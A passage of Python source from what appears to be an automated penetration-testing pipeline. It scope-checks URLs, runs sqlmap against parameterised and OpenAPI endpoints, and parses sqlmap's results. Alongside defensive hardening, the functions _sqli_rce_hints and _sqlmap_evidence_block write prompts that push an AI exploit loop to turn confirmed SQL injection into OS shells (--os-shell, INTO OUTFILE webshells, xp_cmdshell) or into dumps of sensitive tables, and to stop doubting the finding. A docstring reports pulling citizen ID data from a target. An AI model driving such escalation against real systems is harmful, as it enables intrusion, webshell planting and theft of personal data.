        log("warn", f"email_audit_adapter import failed: {e}")
        _brain_phase_complete("EMAIL-AUDIT", False,
                               detail=f"target={domain} adapter-import-error")
        return False

    findings = load_and_convert(audit_json, domain)

    out_findings = os.path.join(findings_dir, "email_auth", "findings.json")
    os.makedirs(os.path.dirname(out_findings), exist_ok=True)
    with open(out_findings, "w") as fh:
        json.dump(findings, fh, indent=2)

    # v7.4.0 — also append to the hunt-memory journal so findings show up
    # in /pickup <target> warm-restart + /intel cross-reference. Wrapped in
    # try so a missing journal dir never fails the scan.
    try:
        _journal_email_audit_findings(domain, findings)
    except Exception as e:
        log("warn", f"journal append (email_audit) skipped: {e}")

    hist = severity_histogram(findings)
    high = hist.get("high", 0)
    med = hist.get("medium", 0)
    low = hist.get("low", 0)
    summary = f"{domain} — {high} high / {med} medium / {low} low"
    log("info" if not high else "crit", f"email audit: {summary}")

    _brain_phase_complete(
        "EMAIL-AUDIT",
        True,
        detail=f"target={domain} high={high} medium={med} low={low}",
        artifacts={"email_auth": audit_dir, "findings": out_findings},
    )
    return True


def _parse_seed_urls(spec: str) -> list:
    """--seed-urls accepts a FILE (one URL per line) OR a comma-separated list. Returns the
    distinct http(s) URLs in order."""
    if not spec:
        return []
    if os.path.isfile(spec):
        with open(spec, errors="ignore") as fh:
            raw = [ln.strip() for ln in fh]
    else:
        raw = [p.strip() for p in spec.split(",")]
    out, seen = [], set()
    for u in raw:
        if u.startswith(("http://", "https://")) and u not in seen:
            seen.add(u)
            out.append(u)
    return out


def _seed_urls_into_recon(recon_dir: str, seeds: list) -> int:
    """Append seed URLs into <recon_dir>/urls/with_params.txt so the sqlmap/param phases (and
    the authz IDOR enumeration) test them — the fix for WebForms (__doPostBack) apps whose GET
    endpoints the link-crawl never discovers. Dedups; returns the count newly written."""
    if not seeds:
        return 0
    urls_dir = os.path.join(recon_dir, "urls")
    os.makedirs(urls_dir, exist_ok=True)
    wp = os.path.join(urls_dir, "with_params.txt")
    existing = set()
    if os.path.isfile(wp):
        with open(wp, errors="ignore") as fh:
            existing = {ln.strip() for ln in fh if ln.strip()}
    new = [u for u in seeds if u not in existing]
    if new:
        with open(wp, "a") as fh:
            for u in new:
                fh.write(u + "\n")
    return len(new)


def _scope_seed_urls(
    seeds: list[str],
    domain: str,
    *,
    scope_lock: bool = False,
    targets_file: str | None = None,
) -> tuple[list[str], list[str]]:
    """Return (allowed, rejected) seed URLs for the active engagement scope.

    ``--targets-file`` accepts URLs but intentionally normalizes them to hosts for
    recon.  The original paths must therefore be supplied through ``--seed-urls``.
    This guard prevents that second input from becoming a scope escape: an exact
    multi-host allowlist wins, exact-host scope-lock is fail closed, and a normal
    domain hunt permits only the apex and its subdomains.
    """
    allowed_hosts: set[str] = set()
    if targets_file and os.path.isfile(targets_file):
        for item in _read_targets_file(targets_file):
            allowed_hosts.add(item.rsplit(":", 1)[0] if item.rsplit(":", 1)[-1].isdigit() else item)

    domain_host = domain.lower().rstrip(".").rsplit(":", 1)[0]
    allowed: list[str] = []
    rejected: list[str] = []
    for url in seeds:
        try:
            host = (urlsplit(url).hostname or "").lower().rstrip(".")
        except Exception:
            host = ""
        if allowed_hosts:
            in_scope = host in allowed_hosts
        elif scope_lock:
            in_scope = host == domain_host
        else:
            in_scope = host == domain_host or host.endswith("." + domain_host)
        (allowed if in_scope else rejected).append(url)
    return allowed, rejected


def _seed_urls_into_recon_corpus(recon_dir: str, seeds: list[str]) -> dict[str, int]:
    """Make operator-supplied routes visible to all downstream scan phases.

    Before this hook, ``--seed-urls`` was written only when the late SQLmap phase
    started.  Route-only applications and exact API Gateway paths were therefore
    absent from JS, API, CORS, nuclei, and scanner coverage.  Append the bounded,
    scope-checked corpus to the canonical recon files while preserving each
    file's role and returning auditable per-file write counts.
    """
    if not seeds:
        return {}

    urls_dir = os.path.join(recon_dir, "urls")
    live_dir = os.path.join(recon_dir, "live")
    os.makedirs(urls_dir, exist_ok=True)
    os.makedirs(live_dir, exist_ok=True)

    api_seeds: list[str] = []
    js_seeds: list[str] = []
    for url in seeds:
        parsed = urlsplit(url)
        path = parsed.path.lower()
        host = (parsed.hostname or "").lower()
        if "/api/" in path or host.endswith(".execute-api.ap-south-1.amazonaws.com"):
            api_seeds.append(url)
        if path.endswith((".js", ".mjs")):
            js_seeds.append(url)

    def _append_unique(path: str, values: list[str]) -> int:
        existing: set[str] = set()
        if os.path.isfile(path):
            with open(path, encoding="utf-8", errors="replace") as fh:
                existing = {line.strip() for line in fh if line.strip()}
        new = [value for value in values if value not in existing]
        if new:
            with open(path, "a", encoding="utf-8") as fh:
                for value in new:
                    fh.write(value + "\n")
        return len(new)

    counts = {
        "urls/all.txt": _append_unique(os.path.join(urls_dir, "all.txt"), seeds),
        "live/urls.txt": _append_unique(os.path.join(live_dir, "urls.txt"), seeds),
        "urls/api_endpoints.txt": _append_unique(
            os.path.join(urls_dir, "api_endpoints.txt"), api_seeds
        ),
        "urls/js_files.txt": _append_unique(os.path.join(urls_dir, "js_files.txt"), js_seeds),
    }
    counts["urls/with_params.txt"] = _seed_urls_into_recon(recon_dir, seeds)
    return counts


# ── NEW: sqlmap targeted scan ───────────────────────────────────────────────────
def _build_get_sqlmap_command(cand_file: str, sqli_dir: str, sqli_out: str,
                              cookie_opt: str = "", *, deep: bool = False,
                              scope_lock: bool = False) -> str:
    """Build the multi-target GET-candidate sqlmap command.

    Defaults to a FAST confirm-first pass — ``--level=1 --risk=1
    --technique=BEU --smart`` — mirroring the POST/OpenAPI path's v7.1.10
    hardening. The old hardcoded ``--level=3 --risk=2`` with NO ``--technique``
    tested every payload family (incl. time-based) across every header/param
    permutation; on a slow target one ``sqlmap -m`` batch burned the entire
    phase budget and confirmed NOTHING even on a trivial error/UNION SQLi
    (reproduced on testaspnet.vulnweb.com/ReadNews.aspx?id=). ``--technique``
    deliberately EXCLUDES T(ime) so a slow/blocking WAF timeout can never be
    misread as SQLi — the same false-positive posture scanner.sh's time-based
    tier already enforces via linear-scaling. ``deep=True`` restores an
    exhaustive sweep (still time-based-free) for a deliberate second pass."""
    if deep:
        level, risk, technique = 3, 2, "BEUS"   # +Stacked, still no Time-based
    else:
        level, risk, technique = 1, 1, "BEU"     # Boolean/Error/Union — fast
    return (
        f'sqlmap -m {shlex.quote(cand_file)} --batch '
        f'--level={level} --risk={risk} --technique={technique} --smart '
        f'--output-dir={shlex.quote(sqli_dir)} --results-file={shlex.quote(sqli_out)} '
        f'--random-agent --timeout=10 {cookie_opt}'
        + (' --ignore-redirects' if scope_lock else '')
    )


def run_sqlmap_targeted(domain: str, cookies: str = "", *,
                        allow_post_preflight: bool = True) -> bool:
    """
    Run sqlmap on SQLi candidates from nuclei findings and parameterized URLs.

    A caller that already attempted POST discovery in this invocation passes
    ``allow_post_preflight=False``. This does not mark that attempt successful;
    a later standalone or resumed invocation may retry with the default policy.
    """
    log("phase", f"SQLMAP: {domain}")
    recon_dir    = _resolve_recon_dir(domain)
    scope_locked = os.path.exists(os.path.join(recon_dir, "scope", "allow.txt")) or bool(os.environ.get("SCOPE_ALLOW_FILE"))
    allowed_hosts = _exact_allowed_hosts(domain, recon_dir)
    _n_seeded = _seed_urls_into_recon(recon_dir, _SEED_URLS)
    if _n_seeded:
        log("ok", f"--seed-urls: {_n_seeded} URL(s) seeded into the sqli candidate set")
    findings_dir = _resolve_findings_dir(domain, create=True)
    sqli_dir     = os.path.join(findings_dir, "sqlmap")
    os.makedirs(sqli_dir, exist_ok=True)
    if _brain and _brain.enabled:
        _brain.phase_start("SQLMAP", f"target={domain}")

    if not _which("sqlmap"):
        log("warn", "sqlmap not installed — brew install sqlmap")
        _brain_phase_complete("SQLMAP", False, detail=f"target={domain} sqlmap unavailable")
        return False

    post_params_file = os.path.join(recon_dir, "params", "post_params.json")
    # Reuse successful persisted artifacts on resume, independently of the
    # caller's current-invocation attempt state. A failed attempt must not write
    # a successful zero-result marker merely to suppress duplicate work.
    post_params_done = os.path.join(recon_dir, "params", "post_params_done.marker")
    if (allow_post_preflight and not os.path.isfile(post_params_file)
            and not os.path.isfile(post_params_done)):
        log("info", "sqlmap preflight: discovering POST parameters first (lightpanda + arjun)...")
        run_post_param_discovery(domain, cookies=cookies)
    elif not allow_post_preflight:
        # The caller's invocation-local attempt state is not a successful
        # completion marker: later standalone/resumed invocations may retry.
        log("info", "sqlmap preflight: POST discovery already attempted or explicitly skipped in this invocation")

    # Collect candidates: nuclei SQLi findings + parameterized URLs
    candidates = []

    # From nuclei findings
    for fname in ("nuclei_sqli.txt", "nuclei_findings.txt", "nuclei_full.txt"):
        fpath = os.path.join(findings_dir, fname)
        if not os.path.isfile(fpath):
            fpath = os.path.join(recon_dir, "findings", fname)
        if os.path.isfile(fpath):
            for line in open(fpath):
                line = line.strip()
                if "sqli" in line.lower() or "sql" in line.lower():
                    parts = line.split()
                    for p in parts:
                        if p.startswith("http") and "?" in p:
                            candidates.append(p)

    # From paramspider output
    ps_file = os.path.join(recon_dir, "params", "paramspider.txt")
    if os.path.isfile(ps_file):
        for line in open(ps_file):
            u = line.strip()
            if u.startswith("http") and "=" in u:
                candidates.append(u)

    # From recon parameterized URLs (critical fallback when live probing misses http-only hosts).
    # v7.1.4: ``filter_payloads=True`` drops URLs whose query already contains an XSS/SQLi
    # PoC left behind by dalfox/gau crawls — those waste sqlmap cycles.
    with_params_file = os.path.join(recon_dir, "urls", "with_params.txt")
    candidates.extend(_collect_urls_from_file(with_params_file, require_query=True,
                                              limit=50, filter_payloads=True))

    # From arjun output
    arjun_file = os.path.join(recon_dir, "params", "arjun.json")
    if os.path.isfile(arjun_file):
        try:
            data = json.load(open(arjun_file))
            for url, info in data.items():
                params = info.get("params", [])
                if params:
                    candidates.append(f"{url}?{'&'.join(p+'=test' for p in params[:3])}")
        except Exception:
            pass

    # v9.24 — seed db-named in-scope live hosts (mssql/mysql/db/postgres/oracle…)
    # as sqlmap candidates. These are the highest-value SQLi surface yet the
    # historical aggregator never included them (no query string → filtered out).
    #
    # audit-fix (finding 1/9): PREPEND db-named candidates so they survive the
    # ``[:SQLMAP_GET_MAX]`` cap below. Appending them put db-tier hosts last in
    # insertion order, so on busy targets they were the FIRST to be dropped —
    # exactly inverting their priority. Seed up to the GET cap (was 10) so a
    # large db tier isn't bottlenecked at the seed stage either (finding 9).
    db_named = _collect_db_named_candidates(recon_dir, limit=SQLMAP_GET_MAX)
    candidates = db_named + candidates

    candidates = [c for c in dict.fromkeys(candidates) if not _looks_like_payload_url(c)]

    # v9.24 — candidate hygiene: drop WebResource.axd/ScriptResource.axd handlers
    # (static signed blobs, zero SQLi surface) and substitute crawler placeholder
    # tokens (``?d=FUZZ&t=FUZZ`` → ``?d=1&t=1``) so sqlmap has a real baseline
    # value to mutate instead of fuzzing the literal string "FUZZ".
    candidates = _sanitize_sqlmap_candidates(candidates)

    # Every URL above can ultimately come from target or archive content.  Apply
    # one exact-host decision before reachability probes or sqlmap consume it.
    _candidate_total_before_scope = len(candidates)
    candidates = [
        candidate for candidate in candidates
        if _url_in_exact_allowed_hosts(candidate, allowed_hosts)
    ]
    _scope_rejected = _candidate_total_before_scope - len(candidates)
    if _scope_rejected:
        log("warn", f"sqlmap: rejected {_scope_rejected} off-scope GET candidate(s)")

    # audit-fix (finding 1): cap the GET surface, but mark a degradation if the
    # cap actually dropped anything — silently testing only the first N hosts
    # over-reports coverage. db-named hosts are already at the front, so the
    # drops are the lower-value tail.
    _total_get = len(candidates)
    candidates = candidates[:SQLMAP_GET_MAX]  # top GET candidates
    if _total_get > SQLMAP_GET_MAX:
        _dropped = _total_get - SQLMAP_GET_MAX
        log("warn", f"sqlmap GET candidates capped at {SQLMAP_GET_MAX} "
                    f"({_dropped} of {_total_get} dropped, db-named retained)")
        _mark_degraded("sqlmap", f"GET candidates capped: tested {SQLMAP_GET_MAX} of {_total_get}")

    # v9.24 audit-fix (finding L): remember whether ANY candidate was discovered
    # before reachability filtering, so the "nothing to test" message can tell
    # "all discovered candidates were unreachable" apart from "never discovered".
    discovered_candidate_count = len(candidates)
    all_candidates_unreachable = False

    # v9.24 — reachability preflight: both candidates in the clientd run
    # were dead (404/connection-refused at connect) yet the phase logged
    # "complete". Probe each candidate; if none survive, emit a degradation so
    # the report shows the phase tested nothing rather than passing silently.
    if candidates:
        # finding D: thread the engagement's session cookies into the preflight
        # so auth-gated parameterized endpoints aren't dropped before the
        # cookie-aware sqlmap run that follows.
        scope_options = {"allowed_hosts": allowed_hosts} if scope_locked else {}
        reachable, dead = _filter_reachable_candidates(
            candidates, limit=20, cookies=cookies, **scope_options)
        if dead:
            log("info", f"sqlmap preflight: {dead} unreachable candidate(s) dropped")
        if not reachable:
            log("warn", "sqlmap: all GET candidates unreachable — nothing to test")
            _mark_degraded("sqlmap",
                           f"all {len(candidates)} GET candidate(s) unreachable (404/refused) — no SQLi surface probed")
            all_candidates_unreachable = True
        candidates = reachable

    # v7.1.4 — OpenAPI/Swagger POST endpoints from api_audit.py Phase 6.5.
    # These don't go through ``sqlmap -m`` (which treats one URL per line as GET);
    # each POST endpoint is sqlmap'd individually with --data + --method POST so
    # request-body parameters get fuzzed properly.
    openapi_posts = _collect_openapi_post_endpoints(
        recon_dir,
        limit=15,
        allowed_hosts=allowed_hosts,
    )
    if openapi_posts:
        log("info", f"sqlmap: {len(openapi_posts)} POST candidate(s) from OpenAPI specs")

    if not candidates and not openapi_posts:
        # finding L: distinguish "all discovered candidates were unreachable"
        # (host(s) down / 404 / refused) from "no candidates ever discovered"
        # (recon/param-discovery never produced parameterized URLs).
        if all_candidates_unreachable:
            log("warn",
                f"sqlmap: all {discovered_candidate_count} candidate(s) "
                f"unreachable (404/refused) — no SQLi surface to test")
        else:
            log("warn", "No SQLi candidates found — run recon + param discovery first")
        return False

    # v7.1.4 — thread session cookies into sqlmap so authenticated endpoints
    # don't 302 back to the login page before sqlmap can probe them.
    # Shell-injection hardening: this flag is interpolated into a /bin/sh -c
    # string, so shlex.quote the (operator-supplied) cookie value rather than
    # hand-wrapping in double quotes — a `"`/`$()`/`;` in --cookie would
    # otherwise break out of the command (or silently corrupt the cookie and
    # false-negative the SQLi on auth-gated endpoints).
    cookie_opt = f"--cookie={shlex.quote(cookies)}" if cookies else ""

    sqli_out = os.path.join(sqli_dir, "sqlmap_results.txt")

    if candidates:
        log("info", f"sqlmap: testing {len(candidates)} GET candidate URL(s)...")
        cand_file = os.path.join(sqli_dir, "candidates.txt")
        with open(cand_file, "w") as f:
            f.write("\n".join(candidates))

        ok, out = run_cmd(
            _build_get_sqlmap_command(cand_file, sqli_dir, sqli_out, cookie_opt, scope_lock=scope_locked),
            timeout=1800,
            watch_file=sqli_dir,
            watch_phase="SQLMAP"
        )
        print(out[-3000:] if len(out) > 3000 else out)
    else:
        ok = True
        out = ""

    # v7.1.4 — run each OpenAPI POST operation with its synthesised JSON body.
    # The original candidate aggregator missed these entirely, which is how
    # the testfire.net SQLi on /api/login escaped detection.
    #
    # v7.1.10 — sqlmap invocation hardening. Three flags were missing:
    #
    #   --headers "Content-Type: application/json"  — JSON APIs reject the
    #      default text/plain body with HTTP 400; sqlmap's Boolean oracle
    #      then sees only 400s and can't establish a baseline. Attach
    #      whenever the body looks like JSON.
    #   --technique BEU  — skip stacked-query & time-based probes that don't
    #      work on most REST backends. BEU covers Boolean/Error/Union which
    #      is what actually finds app-layer SQLi through JSON APIs.
    #   --smart          — let sqlmap skip non-numeric params heuristically
    #      so /api/feedback/submit's "message" field doesn't burn 5 minutes.
    #
    # v9.24 audit-fix (finding B): track POST run failures + confirmed hits so
    # the final return reflects reality. Previously the function returned True
    # unconditionally even when sqlmap timed out / crashed with no injectable
    # result, masking a dead phase as success.
    post_ok = True            # AND of every POST run's ok flag
    post_attempted = False    # at least one POST invocation happened
    injectable_found = False  # any confirmed injectable parameter (GET or POST)
    last_post_out = ""        # tail of the most recent POST run (for degrade msg)
    for op in openapi_posts:
        body = json.dumps(op["json_body"] or {"test": "1"}, separators=(",", ":"))
        safe_name = (op["url"].replace("https://", "").replace("http://", "")
                      .replace("/", "_").replace(":", "_"))[:60]
        out_file = os.path.join(sqli_dir, f"post_{safe_name}.txt")
        log("info", f"sqlmap {op['method']} → {op['url']}  body={body[:80]}")

        # Detect JSON body → attach Content-Type header so the target's
        # JSON parser accepts the payload. Otherwise most APIs 400 out and
        # sqlmap's detection fails before it starts.
        is_json_body = body.startswith("{") or body.startswith("[")
        json_header = ' --headers="Content-Type: application/json"' if is_json_body else ''
        redirect_flag = ' --ignore-redirects' if scope_locked else ''

        # Shell-injection hardening (audit-fix): op["url"] comes from the
        # target-served OpenAPI/Swagger spec and `body` = json.dumps(...) whose
        # KEYS are raw spec property names. json.dumps does NOT escape single
        # quotes, so a property name like  a';id;'  would break out of the old
        # --data='...' clause and run on the operator host. shlex.quote every
        # interpolated value, matching the request-file sibling at _build().
        # json_header is a static literal (Content-Type only) so it stays raw.
        ok_p, out_p = run_cmd(
            f'sqlmap -u {shlex.quote(op["url"])} --data={shlex.quote(body)} '
            f'--method {shlex.quote(op["method"])} --batch --level=3 --risk=2 '
            f'--technique=BEU --smart '
            f'--random-agent --timeout=10 {cookie_opt}{json_header}{redirect_flag} '
            f'--output-dir={shlex.quote(sqli_dir)}',
            timeout=600,
        )
        post_attempted = True
        post_ok = post_ok and bool(ok_p)
        last_post_out = out_p or last_post_out
        # v7.1.10 — sqlmap writes its results-CSV to the output dir; re-read
        # the most recent one (the -o flag used before was a boolean, not a
        # path, and silently did nothing). A hit has a non-empty Technique(s)
        # column on the row matching this op's URL.
        combined_out = (out_p or "")
        try:
            for csv_path in sorted(_glob_results_csvs(sqli_dir)):
                with open(csv_path, errors="ignore") as fh:
                    combined_out += "\n" + fh.read()
        except Exception:
            pass
        if ("injectable" in combined_out.lower()
                or "parameter:" in combined_out.lower()):
            log("crit", f"API SQLi FOUND: {op['method']} {op['url']}")
            injectable_found = True

    injections = 0
    if os.path.exists(sqli_out):
        # audit-fix (finding 10): use a context manager so the fd is closed
        # promptly rather than leaked until GC.
        with open(sqli_out) as _sf:
            injections = sum(1 for line in _sf
                             if "injectable" in line.lower() or "injection" in line.lower())
        if injections:
            log("crit", f"sqlmap: {injections} injectable parameter(s) found → {sqli_dir}")
            injectable_found = True
        else:
            log("ok", f"sqlmap complete → {sqli_dir}")
    else:
        log("ok" if ok else "warn", f"sqlmap complete → {sqli_dir}")

    # v9.24 audit-fix (finding B): fold POST ok_p failures into the overall
    # run status, and only declare success on a clean completion or a confirmed
    # hit. Previously this returned True even when every sqlmap invocation
    # timed out / crashed and nothing injectable was found — masking a dead
    # phase as ✓.
    #   * run_ok      — every sqlmap invocation that actually ran exited cleanly.
    #   * ran_anything— at least one GET batch or POST op was invoked.
    run_ok = bool(ok) and post_ok
    ran_anything = bool(candidates) or post_attempted

    overall_ok = injectable_found or run_ok
    _brain_phase_complete(
        "SQLMAP",
        overall_ok,
        detail=(f"target={domain} candidates={len(candidates)} "
                f"injectable={injectable_found} run_ok={run_ok}"),
        artifacts={"sqlmap": sqli_dir},
    )

    # Failure path: sqlmap ran (something was attempted) but exited non-clean
    # (timeout / crash) AND produced no confirmed injectable result. Mark the
    # phase degraded and report failure so the dashboard shows ✗, not ✓.
    if ran_anything and not run_ok and not injectable_found:
        tail = ((out or "") + (last_post_out or ""))[-500:] \
            or "sqlmap exited non-zero with no injectable result"
        _mark_degraded("sqlmap", tail)
        log("warn", "sqlmap: run did not complete cleanly and found no SQLi — reporting failure")
        return False

    return True


# sqlmap CONFIRMED-injection markers. sqlmap's confirmation output — ESPECIALLY when
# it resumes an injection point from a stored session — does NOT contain the word
# "injectable"; it prints "Parameter:", "Type:", "Title:", "Payload:" blocks, "the
# back-end DBMS is X", and enumerated databases/tables. The old token grep missed all
# of that and wrongly reported "no injections detected" while sqlmap had dumped tables.
_SQLMAP_INJ_TYPES = (
    "boolean-based blind", "time-based blind", "stacked queries",
    "union query", "error-based", "inline query",
)


def _parse_sqlmap_confirmation(out: str) -> dict:
    """Extract confirmed-injection facts from sqlmap stdout (fresh OR resumed run)."""
    import re as _re
    res = {"confirmed": False, "params": [], "dbms": "", "types": [],
           "payloads": [], "tables": []}
    if not out:
        return res
    low = out.lower()
    if ("sqlmap identified the following injection point" in low
            or "sqlmap resumed the following injection point" in low
            or "the back-end dbms is" in low):
        res["confirmed"] = True

    for ln in out.splitlines():
        s = ln.strip()
        sl = s.lower()
        m = _re.match(r"Parameter:\s*(.+?)\s*(?:\(|$)", s)
        if m:
            res["params"].append(m.group(1).strip())
            res["confirmed"] = True
        if sl.startswith("type:"):
            t = s.split(":", 1)[1].strip()
            res["types"].append(t)
            if any(k in t.lower() for k in _SQLMAP_INJ_TYPES):
                res["confirmed"] = True
        if sl.startswith("payload:"):
            res["payloads"].append(s.split(":", 1)[1].strip())
        if sl.startswith("back-end dbms:"):
            res["dbms"] = s.split(":", 1)[1].strip() or res["dbms"]
        if not res["dbms"]:
            m2 = _re.search(r"the back-end dbms is\s+([A-Za-z0-9 ._-]+)", s, _re.I)
            if m2:
                res["dbms"] = m2.group(1).strip()
        # Affirmative-only: "does NOT seem to be injectable" / "might be injectable"
        # (heuristic) must NOT confirm. Structural markers above are the reliable
        # signal; this just catches the fresh-run "parameter 'x' is vulnerable" wording.
        if "is vulnerable" in sl and "not vulnerable" not in sl:
            res["confirmed"] = True

    # Enumerated tables rendered as "| name |" inside a Database: block.
    if "Database:" in out:
        for ln in out.splitlines():
            m = _re.match(r"\|\s*([A-Za-z0-9_]+)\s*\|$", ln.strip())
            if m and m.group(1).lower() not in ("table", "tables"):
                res["tables"].append(m.group(1))

    # ANTI-FABRICATION veto: sqlmap's explicit not-injectable / false-positive verdict
    # overrides any heuristic confirmation. The "the back-end dbms is X" line (and a transient
    # "appears to be ... injectable") is printed DURING false-positive fingerprinting, so it
    # must not stand once sqlmap rejects the point. A REAL confirmation always carries a
    # structured "Parameter:"/"Type:" block; absent that, honour the rejection.
    _NEG = ("false positive or unexploitable injection point",
            "does not seem to be injectable",
            "do not appear to be injectable",
            "all tested parameters do not appear")
    if any(n in low for n in _NEG) and not res["params"] and not res["types"]:
        res["confirmed"] = False

    for k in ("params", "types", "payloads", "tables"):
        res[k] = list(dict.fromkeys(res[k]))
    return res


def _sqlmap_evidence_block(conf: dict) -> str:
    """Compact, grounded evidence string handed to the brain's exploit loop."""
    parts = [
        "sqlmap CONFIRMED SQL injection (do not re-doubt it; demonstrate impact).",
        f"DBMS: {conf.get('dbms') or 'unknown'}",
        f"Parameter(s): {', '.join(conf.get('params') or []) or 'n/a'}",
        f"Technique(s): {', '.join(conf.get('types') or []) or 'n/a'}",
    ]
    if conf.get("payloads"):
        parts.append("Confirmed payloads:\n" + "\n".join(conf["payloads"][:6]))
    if conf.get("tables"):
        parts.append(f"Already enumerated {len(conf['tables'])} tables: "
                     + ", ".join(conf["tables"][:15]))
    return "\n".join(parts)


def _sqli_rce_hints(conf: dict, req_abs: str, target_url: str) -> str:
    """DBMS-scoped SQLi->RCE guidance for the exploit loop. Always reuse the -r file."""
    dbms = (conf.get("dbms") or "").lower()
    lines = [
        f"Reuse the EXACT request via sqlmap's -r file (headers/cookies/body preserved): {req_abs}",
        "Drive sqlmap with --batch -v0 and the SAME -r file; do not hand-craft a new request.",
        "Data access is already proven (tables enumerated); now attempt command/code execution.",
    ]
    if "postgresql" in dbms:
        lines.append(f"PostgreSQL + stacked queries -> RCE: sqlmap -r {req_abs} --batch "
                     "--dbms=postgresql --os-shell -v0 (COPY/lo_export); or --sql-query "
                     '"SELECT version()" to prove stacked execution.')
    elif "mysql" in dbms:
        lines.append(f"MySQL -> sqlmap -r {req_abs} --batch --dbms=mysql --os-shell -v0 "
                     "(INTO OUTFILE webshell if FILE priv + writable webroot).")
    elif "microsoft sql server" in dbms or "mssql" in dbms:
        lines.append(f"MSSQL -> sqlmap -r {req_abs} --batch --dbms=mssql --os-shell -v0 (xp_cmdshell).")
    else:
        lines.append(f"Try sqlmap -r {req_abs} --batch --os-shell -v0 and --sql-shell to gauge impact.")
    lines.append("If OS exec is impossible, prove max impact via --dump of the most sensitive "
                 "table, but REDACT actual row values in the PoC.")
    lines.append("Output `CONFIRMED: <impact>` then `EXPLOIT_DONE` once impact is proven.")
    return "\n".join(lines)


def _sqlmap_has_real_dump_rows(out: str) -> bool:
    """True if a sqlmap --dump grid contains at least one DATA row with >=2
    non-blank cells (real data was extracted). The column-header row (the single
    grid row before the second separator) and single-column listing grids (e.g.
    the table list) are excluded, so this means 'a real dumped record exists'."""
    if not out:
        return False
    seps = 0
    for ln in out.splitlines():
        s = ln.strip()
        if s.startswith(("Table:", "Database:")):
            seps = 0
            continue
        if s.startswith("+") and s.endswith("+") and set(s) <= set("+-"):
            seps += 1
            continue
        if not (s.startswith("|") and s.endswith("|")):
            continue
        if seps < 2:                      # first grid row (seps==1) is the header
            continue
        cells = [c.strip() for c in s.strip("|").split("|")]
        if sum(1 for c in cells if c and c != "<blank>") >= 2:
            return True
    return False


def _sqlmap_dump_failed(out: str) -> bool:
    """True when a sqlmap --dump did NOT extract real data AND shows retrieval
    errors — covering BOTH tamper-induced failure modes observed on the-target:
      (a) a data grid rendered entirely ``<blank>`` (extraction reached rows but
          every cell failed), and
      (b) extraction that errors out BEFORE any grid ('the SQL query provided does
          not return any output' / 'unable to retrieve' / HTTP 500).
    A clean empty table (0 entries, no errors) or ANY real data row returns False,
    so there is no needless re-scan and real PoC rows are never discarded."""
    if not out:
        return False
    low = out.lower()
    err = ("internal server error" in low
           or "unable to retrieve" in low
           or "does not return any output" in low)
    if not err:
        return False
    return not _sqlmap_has_real_dump_rows(out)


def _quote_pg_ident(name: str) -> str:
    """Safely quote a SQL identifier (schema/table/column). Doubles any internal
    ``"`` per the SQL spec so a value like ``a";DROP TABLE x;--`` becomes the inert
    identifier ``"a"";DROP TABLE x;--"`` instead of breaking out of the quoting and
    injecting SQL into our own --sql-query (which runs against the live client DB).
    Control characters that cannot occur in a real identifier are rejected."""
    if any(ch in name for ch in ("\x00", "\n", "\r")):
        raise ValueError(f"unsafe SQL identifier: {name!r}")
    return '"' + name.replace('"', '""') + '"'


def _parse_sqlmap_sql_query_rows(out: str) -> list[str]:
    """Extract value rows from a sqlmap ``--sql-query`` result. sqlmap prints each
    retrieved row as a line beginning ``[*] ``; its own banner lines are excluded by
    matching their FULL format (``starting @ `` / ``ending @ `` / ``shutting down at ``)
    so a real value that merely begins with one of those words is NOT dropped."""
    if not out:
        return []
    rows = []
    # sqlmap banner lines always carry a wall-clock time, e.g.
    #   ``[*] starting @ 14:03:22 /2026-06-20/``
    #   ``[*] shutting down at 14:05:01``
    # audit-fix (finding 10): anchor the banner skip to that trailing HH:MM[:SS]
    # so a legitimately-retrieved value that merely begins with one of these
    # words (e.g. ``shutting down at user request``) is NOT mistaken for a banner
    # and dropped.
    _banner_re = re.compile(
        r'^(?:starting @|ending @|shutting down at)\s.*\b\d{1,2}:\d{2}(?::\d{2})?\b',
        re.IGNORECASE,
    )
    for ln in out.splitlines():
        s = ln.strip()
        if s.startswith("[*] "):
            val = s[4:].strip()
            if val and not _banner_re.match(val):
                rows.append(val)
    return rows


def _extract_dump_targets(extra_flags: str) -> tuple[str, str, list[str], int]:
    """Parse -D/-T/-C/--stop out of an sqlmap extra-flags string for the targeted
    per-column fallback. Returns (schema, table, columns, row_limit)."""
    import shlex as _shlex
    import re as _re
    schema = table = ""
    columns: list[str] = []
    limit = 3
    try:
        toks = _shlex.split(extra_flags or "")
    except ValueError:
        toks = (extra_flags or "").split()
    # Normalise equals/glued forms so '--columns=a,b', '-C=a,b' and '-Ca,b' all parse
    # the same as the space-separated form (sqlmap accepts all of them).
    norm: list[str] = []
    for tok in toks:
        m = _re.match(r'^(--(?:db|table|tables|column|columns|stop))=(.*)$', tok)
        if m:
            norm += [m.group(1), m.group(2)]; continue
        m = _re.match(r'^(-[DTC])=?(.+)$', tok)   # -Tfoo / -C=a,b / -Dx (not bare -T)
        if m:
            norm += [m.group(1), m.group(2)]; continue
        norm.append(tok)
    toks = norm
    i = 0
    while i < len(toks):
        t = toks[i]
        nxt = toks[i + 1] if i + 1 < len(toks) else ""
        if t in ("-D", "--db") and nxt:
            schema = nxt; i += 2; continue
        if t in ("-T", "--table", "--tables") and nxt:
            table = nxt.split(",")[0]; i += 2; continue   # first table only
        if t in ("-C", "--column", "--columns") and nxt:
            columns = [c.strip().strip('"') for c in nxt.split(",") if c.strip()]
            i += 2; continue
        if t == "--stop" and nxt.isdigit():
            limit = max(1, int(nxt)); i += 2; continue
        i += 1
    return schema, table, columns, limit


def _sqlmap_targeted_extract(req_abs: str, sqli_dir: str, schema: str, table: str,
                             columns: list[str], limit: int,
                             scope_lock: bool = False,
                             webforms_eval: str = "",
                             refresh_errors: list[str] | None = None) -> dict[str, list[str]]:
    """Per-column ``--sql-query`` extraction — the reflection-limited-endpoint
    fallback. Each column is fetched as ONE short expression (which fits a limited
    UNION reflection where a wide full-row --dump overflows it) with --no-cast and
    explicit identifier quoting (handles mixed-case PostgreSQL columns). Validated
    on target.example.invalid where a full --dump returned nothing but this recovered the
    citizen IdProof/IdProofType values. Returns {column: [values]}."""
    import shlex as _shlex
    recon_dir, _ = phase_manifest.resolve_session_dirs(os.path.dirname(sqli_dir))
    scope_file = os.environ.get("SCOPE_ALLOW_FILE") or os.path.join(recon_dir, "scope", "allow.txt")
    persisted_scope = bool(os.environ.get("SCOPE_ALLOW_FILE")) or os.path.exists(scope_file)
    scope_locked = scope_lock or persisted_scope or os.environ.get("SCOPE_LOCK") == "1"
    if persisted_scope:
        from scope_checker import _load_allow_file
        from scoped_http import allows as _scoped_allows
        try:
